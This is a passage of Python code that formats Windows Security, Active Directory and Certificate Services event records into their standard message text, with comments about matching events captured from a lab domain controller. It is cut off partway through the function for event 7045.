# msobjs.dll message codes used in the AccessList / Properties fields. Directory-service
# rights live in the %%768x range; standard rights in %%153x. The previous table conflated
# the two, so a Read Property access was emitted as "%%1537" (DELETE).
_PROP_CODE_TO_NAME = {
    "%%7680": "Create Child",
    "%%7681": "Delete Child",
    "%%7682": "List Contents",
    "%%7683": "Write Self",
    "%%7684": "Read Property",
    "%%7685": "Write Property",
    "%%7686": "Delete Tree",
    "%%7687": "List Object",
    "%%7688": "Control Access",
    "%%1537": "DELETE",
    "%%1538": "READ_CONTROL",
    "%%1539": "WRITE_DAC",
    "%%1540": "WRITE_OWNER",
    "%%5649": "Query secret value",
}


def _msg_4662(d):
    accesses = _ACCESS_MASK_TO_NAME.get(d.get('AccessMask', ''), 'Control Access')
    props_raw = d.get('Properties', '')
    props_rendered = props_raw
    for code, name in _PROP_CODE_TO_NAME.items():
        props_rendered = props_rendered.replace(code, name)
    return (
        "An operation was performed on an object.\r\n\r\n"
        "Subject :\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Object:\r\n"
        f"\tObject Server:\t\tDS\r\n"
        f"\tObject Type:\t\t{d.get('ObjectType','')}\r\n"
        f"\tObject Name:\t\t{d.get('ObjectName','')}\r\n"
        f"\tHandle ID:\t\t{d.get('HandleId','0x0')}\r\n\r\n"
        "Operation:\r\n"
        f"\tOperation Type:\t\t{d.get('OperationType','Object Access')}\r\n"
        f"\tAccesses:\t\t{accesses}\r\n"
        f"\t\t\t\t\r\n"
        f"\tAccess Mask:\t\t{d.get('AccessMask','')}\r\n"
        f"\tProperties:\t\t{props_rendered}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tParameter 1:\t\t{d.get('AdditionalInfo','-')}\r\n"
        f"\tParameter 2:\t\t"
    )


def _msg_1644(d):
    """1644 — Directory Service LDAP search diagnostics.

    Layout copied from the tenant's own agent-collected 1644 rows
    (`ExampleCorp-DC1`, provider Microsoft-Windows-ActiveDirectory_DomainService),
    including the blank line before each label and the trailing value space that
    the real rendering carries. Parameter names follow what that parser stores:
    param1 starting node, param2 filter, param3/param4 visited/returned entries,
    param5 client, param6 scope, param7 attribute selection, param9 used indexes,
    param17 user. Zero-valued counters are omitted, as the real rows do.
    """
    return (
        "Internal event: A client issued a search operation with the following options. \r\n\r\n"
        f" Client:\r\n{d.get('param5','')} \r\n"
        f"Starting node:\r\n{d.get('param1','')} \r\n"
        f"Filter:\r\n{d.get('param2','')} \r\n"
        f"Search scope:\r\n{d.get('param6','')} \r\n"
        f"Attribute selection:\r\n{d.get('param7','')} \r\n"
        "Server controls:\r\n \r\n"
        f"Visited entries:\r\n{d.get('param3','')} \r\n"
        f"Returned entries:\r\n{d.get('param4','')} \r\n"
        f"Used indexes:\r\n{d.get('param9','')} \r\n"
        "Pages referenced:\r\n0 \r\n"
        "Pages read from disk:\r\n0 \r\n"
        "Pages preread from disk:\r\n0 \r\n"
        "Clean pages modified:\r\n0 \r\n"
        "Dirty pages modified:\r\n0 \r\n"
        "Search time (ms):\r\n1 \r\n"
        "Attributes returned:\r\n0 \r\n"
        f"Additional Data\r\nUser:\r\n{d.get('param17','')} "
    )


def _msg_4656(d):
    return (
        "A handle to an object was requested.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Object:\r\n"
        f"\tObject Server:\t\tSecurity\r\n"
        f"\tObject Type:\t\t{d.get('ObjectType','')}\r\n"
        f"\tObject Name:\t\t{d.get('ObjectName','')}\r\n"
        f"\tHandle ID:\t\t{d.get('HandleId','')}\r\n"
        f"\tResource Attributes:\t{d.get('ResourceAttributes','')}\r\n\r\n"
        "Process Information:\r\n"
        f"\tProcess ID:\t\t{d.get('ProcessId','')}\r\n"
        f"\tProcess Name:\t\t{d.get('ProcessName','')}\r\n\r\n"
        "Access Request Information:\r\n"
        f"\tTransaction ID:\t\t{d.get('TransactionId','')}\r\n"
        f"\tAccesses:\t\t{d.get('AccessList','')}\r\n"
        f"\tAccess Mask:\t\t{d.get('AccessMask','')}\r\n"
        f"\tPrivileges Used for Access Check:\t{d.get('PrivilegeList','')}\r\n"
        f"\tRestricted SID Count:\t{d.get('RestrictedSidCount','0')}"
    )


def _msg_4663(d):
    return (
        "An attempt was made to access an object.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Object:\r\n"
        f"\tObject Server:\t\tSecurity\r\n"
        f"\tObject Type:\t\t{d.get('ObjectType','')}\r\n"
        f"\tObject Name:\t\t{d.get('ObjectName','')}\r\n"
        f"\tHandle ID:\t\t{d.get('HandleId','')}\r\n"
        f"\tResource Attributes:\t{d.get('ResourceAttributes','')}\r\n\r\n"
        "Process Information:\r\n"
        f"\tProcess ID:\t\t{d.get('ProcessId','')}\r\n"
        f"\tProcess Name:\t\t{d.get('ProcessName','')}\r\n\r\n"
        "Access Request Information:\r\n"
        f"\tAccesses:\t\t{d.get('AccessList','')}\r\n"
        f"\tAccess Mask:\t\t{d.get('AccessMask','')}"
    )


def _pct_text(v):
    """Render the message-table tokens 4741/4742 store for unset values."""
    return {"%%1793": "<value not set>", "%%1794": "<never>"}.get(v, v)


def _msg_4741(d):
    uac_flags = d.get('UserAccountControl', '%%2080')
    return (
        "A computer account was created.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "New Computer Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Attributes:\r\n"
        f"\tSAM Account Name:\t{d.get('SamAccountName','')}\r\n"
        f"\tDisplay Name:\t\t{d.get('DisplayName','-')}\r\n"
        f"\tUser Principal Name:\t{d.get('UserPrincipalName','-')}\r\n"
        f"\tHome Directory:\t\t{d.get('HomeDirectory','-')}\r\n"
        f"\tHome Drive:\t\t{d.get('HomePath','-')}\r\n"
        f"\tScript Path:\t\t{d.get('ScriptPath','-')}\r\n"
        f"\tProfile Path:\t\t{d.get('ProfilePath','-')}\r\n"
        f"\tUser Workstations:\t{d.get('UserWorkstations','-')}\r\n"
        f"\tPassword Last Set:\t{d.get('PasswordLastSet','')}\r\n"
        f"\tAccount Expires:\t\t{d.get('AccountExpires','%%1794')}\r\n"
        f"\tPrimary Group ID:\t{d.get('PrimaryGroupId','515')}\r\n"
        f"\tAllowedToDelegateTo:\t{d.get('AllowedToDelegateTo','-')}\r\n"
        f"\tOld UAC Value:\t\t{d.get('OldUacValue','0x0')}\r\n"
        f"\tNew UAC Value:\t\t{d.get('NewUacValue','')}\r\n"
        f"\tUser Account Control:\t{uac_flags}\r\n"
        f"\tUser Parameters:\t{d.get('UserParameters','-')}\r\n"
        f"\tSID History:\t\t{d.get('SidHistory','-')}\r\n"
        f"\tLogon Hours:\t\t{d.get('LogonHours','%%1793')}\r\n"
        f"\tDNS Host Name:\t\t{d.get('DnsHostName','')}\r\n"
        f"\tService Principal Names:\t{_pct_text(d.get('ServicePrincipalNames','-'))}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_4742(d):
    return (
        "A computer account was changed.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Computer Account That Was Changed:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Changed Attributes:\r\n"
        f"\tSAM Account Name:\t{d.get('SamAccountName','')}\r\n"
        f"\tDisplay Name:\t\t{d.get('DisplayName','-')}\r\n"
        f"\tUser Principal Name:\t{d.get('UserPrincipalName','-')}\r\n"
        f"\tHome Directory:\t\t{d.get('HomeDirectory','-')}\r\n"
        f"\tHome Drive:\t\t{d.get('HomePath','-')}\r\n"
        f"\tScript Path:\t\t{d.get('ScriptPath','-')}\r\n"
        f"\tProfile Path:\t\t{d.get('ProfilePath','-')}\r\n"
        f"\tUser Workstations:\t{d.get('UserWorkstations','-')}\r\n"
        f"\tPassword Last Set:\t{d.get('PasswordLastSet','-')}\r\n"
        f"\tAccount Expires:\t\t{d.get('AccountExpires','-')}\r\n"
        f"\tPrimary Group ID:\t{d.get('PrimaryGroupId','-')}\r\n"
        f"\tAllowedToDelegateTo:\t{d.get('AllowedToDelegateTo','-')}\r\n"
        f"\tOld UAC Value:\t\t{d.get('OldUacValue','')}\r\n"
        f"\tNew UAC Value:\t\t{d.get('NewUacValue','')}\r\n"
        f"\tUser Account Control:\t{d.get('UserAccountControl','-')}\r\n"
        f"\tUser Parameters:\t{d.get('UserParameters','-')}\r\n"
        f"\tSID History:\t\t{d.get('SidHistory','-')}\r\n"
        f"\tLogon Hours:\t\t{d.get('LogonHours','-')}\r\n"
        f"\tDNS Host Name:\t\t{d.get('DnsHostName','')}\r\n"
        f"\tService Principal Names:\t{_pct_text(d.get('ServicePrincipalNames','-'))}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_4781(d):
    return (
        "The name of an account was changed.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Account That Was Changed:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n"
        f"\tOld Account Name:\t{d.get('OldTargetUserName','')}\r\n"
        f"\tNew Account Name:\t{d.get('NewTargetUserName','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_5136(d):
    return (
        "A directory service object was modified.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Directory Service:\r\n"
        f"\tName:\t\t{d.get('DSName','')}\r\n"
        f"\tType:\t\t{d.get('DSType','%%14676')}\r\n\r\n"
        "Object:\r\n"
        f"\tDN:\t\t{d.get('ObjectDN','')}\r\n"
        f"\tGUID:\t\t{d.get('ObjectGUID','')}\r\n"
        f"\tClass:\t\t{d.get('ObjectClass','')}\r\n\r\n"
        "Attribute:\r\n"
        f"\tLDAP Display Name:\t{d.get('AttributeLDAPDisplayName','')}\r\n"
        f"\tSyntax (OID):\t\t{d.get('AttributeSyntaxOID','')}\r\n"
        f"\tValue:\t\t{d.get('AttributeValue','')}\r\n\r\n"
        "Operation:\r\n"
        f"\tType:\t\t{d.get('OperationType','')}\r\n"
        f"\tCorrelation ID:\t\t{d.get('OpCorrelationID','')}\r\n"
        f"\tApplication Correlation ID:\t{d.get('AppCorrelationID','-')}"
    )


def _msg_5137(d):
    return (
        "A directory service object was created.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Directory Service:\r\n"
        f"\tName:\t\t{d.get('DSName','')}\r\n"
        f"\tType:\t\t{d.get('DSType','%%14676')}\r\n\r\n"
        "Object:\r\n"
        f"\tDN:\t\t{d.get('ObjectDN','')}\r\n"
        f"\tGUID:\t\t{d.get('ObjectGUID','')}\r\n"
        f"\tClass:\t\t{d.get('ObjectClass','')}\r\n\r\n"
        "Operation:\r\n"
        f"\tCorrelation ID:\t\t{d.get('OpCorrelationID','')}\r\n"
        f"\tApplication Correlation ID:\t{d.get('AppCorrelationID','-')}"
    )


def _msg_4728(d):
    return (
        "A member was added to a security-enabled global group.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Member:\r\n"
        f"\tSecurity ID:\t\t{d.get('MemberSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('MemberName','')}\r\n\r\n"
        "Group:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tGroup Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tGroup Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_4732(d):
    return (
        "A member was added to a security-enabled local group.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Member:\r\n"
        f"\tSecurity ID:\t\t{d.get('MemberSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('MemberName','')}\r\n\r\n"
        "Group:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tGroup Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tGroup Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_4756(d):
    return (
        "A member was added to a security-enabled universal group.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Member:\r\n"
        f"\tSecurity ID:\t\t{d.get('MemberSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('MemberName','')}\r\n\r\n"
        "Group:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tGroup Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tGroup Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_4729(d):
    return (
        "A member was removed from a security-enabled global group.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Member:\r\n"
        f"\tSecurity ID:\t\t{d.get('MemberSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('MemberName','')}\r\n\r\n"
        "Group:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tGroup Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tGroup Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_4733(d):
    return (
        "A member was removed from a security-enabled local group.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Member:\r\n"
        f"\tSecurity ID:\t\t{d.get('MemberSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('MemberName','')}\r\n\r\n"
        "Group:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tGroup Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tGroup Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_4757(d):
    return (
        "A member was removed from a security-enabled universal group.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Member:\r\n"
        f"\tSecurity ID:\t\t{d.get('MemberSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('MemberName','')}\r\n\r\n"
        "Group:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tGroup Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tGroup Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tPrivileges:\t\t{d.get('PrivilegeList','-')}"
    )


def _msg_4886(d):
    # Captured from a real 4886 on DC1.lab.local (2026-11-20) and byte-identical for
    # the captured field set. Attributes starts with a newline, so "Attributes:\t" is
    # followed by a blank-looking line before the cdc/rmd/ccm block; RequestClientInfo
    # does the same. A request-supplied SAN renders on its own line, as in 4887.
    san = str(d.get("SubjectAlternativeName", "")).rstrip("\r\n")
    san_line = f"{san}\r\n" if san else ""
    return (
        "Certificate Services received a certificate request.\r\n\t\r\n"
        f"Request ID:\t{d.get('RequestId','')}\r\n"
        f"Requester:\t{d.get('Requester','')}\r\n"
        f"Attributes:\t{d.get('Attributes','')}\r\n"
        f"Subject from CSR:\t{d.get('Subject','')}\r\n"
        f"Subject Alternative Name from CSR:\r\n{san_line}"
        "\r\n"
        f"Requested Template:\t{d.get('CertificateTemplate','')}\r\n"
        f"RequestOSVersion:\t{d.get('RequestOSVersion','')}\r\n"
        f"RequestCSPProvider:\t{d.get('RequestCSPProvider','')}\r\n"
        f"RequestClientInfo:\t{d.get('RequestClientInfo','')}\r\n"
        f"Authentication Service:\t{d.get('AuthenticationService','')}\r\n"
        f"Authentication Level:\t{d.get('AuthenticationLevel','')}\r\n"
        f"DCOMorRPC:\t\t{d.get('DCOMorRPC','')} "
    )


def _msg_4898(d):
    # Captured verbatim from a real 4898 on DC1.lab.local (2026-11-20). The template
    # identity line is followed by a line holding a single space, then the template's
    # DN, then the two dumps. TemplateContent and SecurityDescriptor are bare-LF
    # multi-line blobs that already end in a newline, hence the extra \r\n here.
    return (
        "Certificate Services loaded a template.\r\n\r\n"
        f"{d.get('TemplateInternalName','')} v{d.get('TemplateVersion','')} "
        f"(Schema V{d.get('TemplateSchemaVersion','')})\r\n"
        " \r\n"
        f"{d.get('TemplateDSObjectFQDN','')}\r\n\r\n"
        "Template Information:\r\n"
        f"\tTemplate Content:\t\t{d.get('TemplateContent','')}\r\n"
        f"\tSecurity Descriptor:\t\t{d.get('SecurityDescriptor','')}\r\n"
        "\r\nAdditional Information:\r\n"
        f"\tDomain Controller:\t{d.get('DCDNSName','')} "
    )


def _msg_4899(d):
    # Layout from the published 4899 message template: "%1 v%2 (Schema V%3)",
    # then %4 (template OID) and %5 (template DN) exactly as the captured 4898
    # renders them, then the Old/New content pair and the DC.
    return (
        "A Certificate Services template was updated.\r\n\r\n"
        f"{d.get('TemplateInternalName','')} v{d.get('TemplateVersion','')} "
        f"(Schema V{d.get('TemplateSchemaVersion','')})\r\n"
        f"{d.get('TemplateOID','')}\r\n"
        f"{d.get('TemplateDSObjectFQDN','')}\r\n"
        "\r\n"
        "Template Change Information:\r\n"
        f"\tOld Template Content:\t{d.get('OldTemplateContent','')}\r\n"
        f"\tNew Template Content:\t{d.get('NewTemplateContent','')}\r\n"
        "\r\n"
        "Additional Information:\r\n"
        f"\tDomain Controller:\t{d.get('DCDNSName','')} "
    )


def _msg_4900(d):
    # 4900 is the CA's "template *security* updated" record — the ACL change on the
    # template object. The published sample carries Old/New Template Content *and*
    # Old/New Security Descriptor; the slot order is New content %7, New SD %8,
    # Old content %9, Old SD %10.
    return (
        "Certificate Services template security was updated.\r\n\r\n"
        f"{d.get('TemplateInternalName','')} v{d.get('TemplateVersion','')} "
        f"(Schema V{d.get('TemplateSchemaVersion','')})\r\n"
        f"{d.get('TemplateOID','')}\r\n"
        f"{d.get('TemplateDSObjectFQDN','')}\r\n"
        "\r\n"
        "Template Change Information:\r\n"
        f"\tOld Template Content:\t{d.get('OldTemplateContent','')}\r\n"
        f"\tNew Template Content:\t{d.get('NewTemplateContent','')}\r\n"
        f"\tOld Security Descriptor:\t{d.get('OldSecurityDescriptor','')}\r\n"
        f"\tNew Security Descriptor:\t{d.get('NewSecurityDescriptor','')}\r\n"
        "\r\n"
        "Additional Information:\r\n"
        f"\tDomain Controller:\t{d.get('DCDNSName','')} "
    )


def _msg_4887(d):
    # Captured verbatim from a real 4887 on DC1.lab.local (2026-11-20).
    san = str(d.get("SubjectAlternativeName", "")).rstrip("\r\n")
    san_line = f"{san}\r\n" if san else ""
    return (
        "Certificate Services approved a certificate request and issued a certificate.\r\n\t\r\n"
        f"Request ID:\t{d.get('RequestId','')}\r\n"
        f"Requester:\t{d.get('Requester','')}\r\n"
        f"Attributes:\t{d.get('Attributes','')}\r\n"
        f"Disposition:\t{d.get('Disposition','')}\r\n"
        f"SKI:\t\t{d.get('SubjectKeyIdentifier','')}\r\n"
        f"Subject:\t{d.get('Subject','')}\r\n"
        f"Subject Alternative Name:\r\n{san_line}"
        "\r\n"
        f"Certificate Template:\t{d.get('CertificateTemplate','')}\r\n"
        f"Serial Number:\t\t{d.get('SerialNumber','')}\r\n"
        f"Authentication Service:\t{d.get('AuthenticationService','')}\r\n"
        f"Authentication Level:\t{d.get('AuthenticationLevel','')}\r\n"
        f"DCOMorRPC:\t\t{d.get('DCOMorRPC','')} "
    )


def _msg_4888(d):
    # 4888 has never been captured here; layout mirrors the captured 4887 with the
    # issued-certificate values (SKI, serial) omitted, which is what a denial carries.
    san = str(d.get("SubjectAlternativeName", "")).rstrip("\r\n")
    san_line = f"{san}\r\n" if san else ""
    return (
        "Certificate Services denied a certificate request.\r\n\t\r\n"
        f"Request ID:\t{d.get('RequestId','')}\r\n"
        f"Requester:\t{d.get('Requester','')}\r\n"
        f"Attributes:\t{d.get('Attributes','')}\r\n"
        f"Disposition:\t{d.get('Disposition','')}\r\n"
        f"Subject:\t{d.get('Subject','')}\r\n"
        f"Subject Alternative Name:\r\n{san_line}"
        "\r\n"
        f"Certificate Template:\t{d.get('CertificateTemplate','')}\r\n"
        f"Authentication Service:\t{d.get('AuthenticationService','')}\r\n"
        f"Authentication Level:\t{d.get('AuthenticationLevel','')}\r\n"
        f"DCOMorRPC:\t\t{d.get('DCOMorRPC','')} "
    )


def _msg_1102(d):
    return (
        "The audit log was cleared.\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t{d.get('SubjectUserName','')}\r\n"
        f"\tDomain Name:\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t{d.get('SubjectLogonId','')}"
    )


def _msg_4697(d):
    return (
        "A service was installed in the system.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Service Information:\r\n"
        f"\tService Name:\t\t{d.get('ServiceName','')}\r\n"
        f"\tService File Name:\t{d.get('ServiceFileName','')}\r\n"
        f"\tService Type:\t\t{d.get('ServiceType','')}\r\n"
        f"\tService Start Type:\t{d.get('ServiceStartType','')}\r\n"
        f"\tService Account:\t{d.get('ServiceAccount','')}"
    )


def _msg_4698(d):
    return (
        "A scheduled task was created.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Task Information:\r\n"
        f"\tTask Name: \t\t{d.get('TaskName','')}\r\n"
        f"\tTask Content: \t\t{d.get('TaskContent','')}\r\n\r\n"
        "Other Information:\r\n"
        f"\tProcessCreationTime: \t\t{d.get('ClientProcessStartKey','')}\r\n"
        f"\tClientProcessId: \t\t\t{d.get('ClientProcessId','')}\r\n"
        f"\tParentProcessId: \t\t\t{d.get('ParentProcessId','')}\r\n"
        f"\tFQDN: \t\t{d.get('FQDN','')}"
    )


def _msg_4699(d):
    return (
        "A scheduled task was deleted.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Task Information:\r\n"
        f"\tTask Name: \t\t{d.get('TaskName','')}\r\n"
        f"\tTask Content: \t\t{d.get('TaskContent','')}"
    )


def _msg_5140(d):
    return (
        "A network share object was accessed.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Network Information:\t\r\n"
        f"\tObject Type:\t\t{d.get('ObjectType','')}\r\n"
        f"\tSource Address:\t\t{d.get('IpAddress','')}\r\n"
        f"\tSource Port:\t\t{d.get('IpPort','')}\r\n\r\n"
        "Share Information:\r\n"
        f"\tShare Name:\t\t{d.get('ShareName','')}\r\n"
        f"\tShare Path:\t\t{d.get('ShareLocalPath','')}\r\n\r\n"
        "Access Request Information:\r\n"
        f"\tAccess Mask:\t\t{d.get('AccessMask','')}\r\n"
        f"\tAccesses:\t\t{d.get('AccessList','')}"
    )


def _msg_5145(d):
    return (
        "A network share object was checked to see whether client can be granted "
        "desired access.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Network Information:\t\r\n"
        f"\tObject Type:\t\t{d.get('ObjectType','')}\r\n"
        f"\tSource Address:\t\t{d.get('IpAddress','')}\r\n"
        f"\tSource Port:\t\t{d.get('IpPort','')}\r\n\r\n"
        "Share Information:\r\n"
        f"\tShare Name:\t\t{d.get('ShareName','')}\r\n"
        f"\tShare Path:\t\t{d.get('ShareLocalPath','')}\r\n"
        f"\tRelative Target Name:\t{d.get('RelativeTargetName','')}\r\n\r\n"
        "Access Request Information:\r\n"
        f"\tAccess Mask:\t\t{d.get('AccessMask','')}\r\n"
        f"\tAccesses:\t\t{d.get('AccessList','')}\r\n"
        f"\tAccess Check Results:\r\n\t\t\t\t{d.get('AccessReason','')}"
    )


def _msg_7045(d):
    return (
        "A service was installed in the system.\r\n\r\n"
        f"Service Name:  {d.get('ServiceName','')}\r\n"
        f"Service File Name:  {d.get('ImagePath','')}\r\n"
        f"Service Type:  {d.get('ServiceType','')}\r\n"
